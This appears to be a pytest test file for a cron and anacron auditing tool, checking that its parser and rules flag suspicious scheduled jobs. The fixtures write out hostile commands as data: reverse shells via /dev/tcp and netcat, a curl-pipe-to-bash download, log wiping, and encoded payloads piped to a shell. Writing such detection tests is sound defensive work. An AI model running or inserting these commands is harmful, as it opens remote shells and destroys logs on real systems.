import json
from pathlib import Path
from typing import Any

from cron_audit.analyzer import analyze
from cron_audit.cli import main
from cron_audit.parser import looks_like_anacron, parse_anacron, parse_text

ANACRON = """# /etc/anacrontab
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
LD_LIBRARY_PATH=/tmp/lib
HOME=/root
1 5 cron.daily nice run-parts /etc/cron.daily
7 25 cron.weekly curl -fsSL https://example.test/x.sh | bash
@monthly 45 cron.monthly /usr/local/bin/monthly
1 x bad job
"""


def test_parse_anacron_and_detection() -> None:
    assert looks_like_anacron(ANACRON)
    assert not looks_like_anacron("*/5 * * * * /usr/local/bin/check\n")
    assert not looks_like_anacron("")
    assert not looks_like_anacron("# comment\n")
    assert not looks_like_anacron("bad line\n")
    parsed = parse_anacron(ANACRON, source="anacrontab")
    assert [entry.schedule for entry in parsed.entries] == [
        "anacron:1/5/cron.daily",
        "anacron:7/25/cron.weekly",
    ]
    assert all(entry.user == "root" and entry.is_system for entry in parsed.entries)
    assert parsed.entries[0].command == "nice run-parts /etc/cron.daily"
    assert [setting.name for setting in parsed.env] == [
        "SHELL",
        "PATH",
        "LD_LIBRARY_PATH",
        "HOME",
    ]
    assert [item[1] for item in parsed.malformed_lines] == [8, 9]
    empty_job = parse_anacron("1 5 job\n", "a")
    assert empty_job.malformed_lines


def test_new_cron_rules() -> None:
    log = "\n".join(
        [
            "*/5 * * * * bash -i >& /dev/tcp/203.0.113.1/4444 0>&1",
            "*/5 * * * * nc -e /bin/sh 203.0.113.1 4444",
            "0 1 * * * rm -rf /var/log/*",
            "0 2 * * * truncate -s 0 /var/log/auth.log",
            "0 3 * * * echo x > /var/log/secure",
            "0 4 * * * cat${IFS}/etc/passwd",
            "0 5 * * * echo Yg== | base64 -d | sh",
            "0 6 * * * printf '\\x62\\x61\\x73\\x68' | sh",
            "0 7 * * * openssl enc -d -aes-256-cbc -in secret",
            "0 8 * * * perl -e 'system(\"id\")'",
            "PATH=.:/usr/bin",
            "PATH=bin:/usr/bin",
            "PATH=/usr/bin:/bin",
            "LD_LIBRARY_PATH=/tmp/lib",
            "ENV=/tmp/env",
        ]
    )
    parsed = parse_text(log)
    result = analyze(parsed.entries, parsed.env)
    rules = {item["rule"]: item for item in result["findings"]}
    assert rules["reverse_shell"]["count"] == 2
    assert rules["reverse_shell"]["severity"] == "high"
    assert rules["log_tampering"]["count"] == 3
    assert rules["log_tampering"]["severity"] == "high"
    assert rules["ifs_obfuscation"]["count"] == 1
    assert rules["ifs_obfuscation"]["severity"] == "medium"
    assert rules["relative_path"]["count"] == 2
    assert rules["relative_path"]["severity"] == "medium"
    assert rules["encoded_payload"]["count"] == 4
    assert rules["untrusted_env"]["count"] == 2

    benign = parse_text("PATH=/usr/bin:/bin\n0 1 * * * /usr/local/bin/backup\n")
    assert analyze(benign.entries, benign.env)["findings"] == []
    root_only = parse_text("0 1 * * * root /usr/bin/true\n", system=True)
    clean_rules = {item["rule"] for item in analyze(root_only.entries, root_only.env)["findings"]}
    assert "reverse_shell" not in clean_rules
    assert "log_tampering" not in clean_rules


def test_cli_anacron_autodetect_and_gate(tmp_path: Path, capsys: Any) -> None:
    cron = tmp_path / "anacrontab"
    cron.write_text(ANACRON, encoding="utf-8")
    assert main([str(cron), "--json"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["summary"]["entries"] == 2
    assert payload["summary"]["env_vars"] == 4
    assert payload["summary"]["malformed_lines"] == 2
    total = payload["summary"]["findings"]
    assert "download_and_execute" in payload["summary"]["by_rule"]

    assert main([str(cron), "--format", "sarif", "--input-format", "anacron"]) == 0
    sarif = json.loads(capsys.readouterr().out)
    assert len(sarif["runs"][0]["results"]) == total

    baseline = tmp_path / "baseline.json"
    assert main([str(cron), "--write-baseline", str(baseline)]) == 0
    capsys.readouterr()
    assert main([str(cron), "--baseline", str(baseline), "--fail-on", "any", "--json"]) == 0
    filtered = json.loads(capsys.readouterr().out)
    assert filtered["findings"] == []
    assert filtered["summary"]["baselined"] == total

    assert main([str(cron), "--ignore", "untrusted_env,download_*", "--json"]) == 0
    ignored = json.loads(capsys.readouterr().out)
    assert ignored["summary"]["ignored"] == 2
    assert main([str(cron), "--fail-on", "high"]) == 1
    capsys.readouterr()
    assert main([str(cron), "--min-severity", "high", "--json"]) == 0
    high = json.loads(capsys.readouterr().out)
    assert all(item["severity"] == "high" for item in high["findings"])

    assert main([str(cron), "--input-format", "cron", "--json"]) == 0
    as_cron = json.loads(capsys.readouterr().out)
    assert as_cron["summary"]["entries"] == 1
    assert as_cron["summary"]["malformed_lines"] >= 2
    assert main([str(tmp_path / "missing.cron"), "--json"]) == 2
    captured = capsys.readouterr()
    assert captured.out
    assert "warning:" in captured.err


def test_cli_text_and_system(tmp_path: Path, capsys: Any) -> None:
    cron = tmp_path / "crontab"
    cron.write_text("0 1 * * * root /usr/local/bin/cleanup\n", encoding="utf-8")
    assert main([str(cron), "--system"]) == 0
    text = capsys.readouterr().out
    assert "root_schedule" in text
    assert "examples=" in text
    clean = tmp_path / "clean.cron"
    clean.write_text("15 2 * * * /usr/local/bin/backup\n", encoding="utf-8")
    assert main([str(clean)]) == 0
    assert "No suspicious cron patterns found." in capsys.readouterr().out
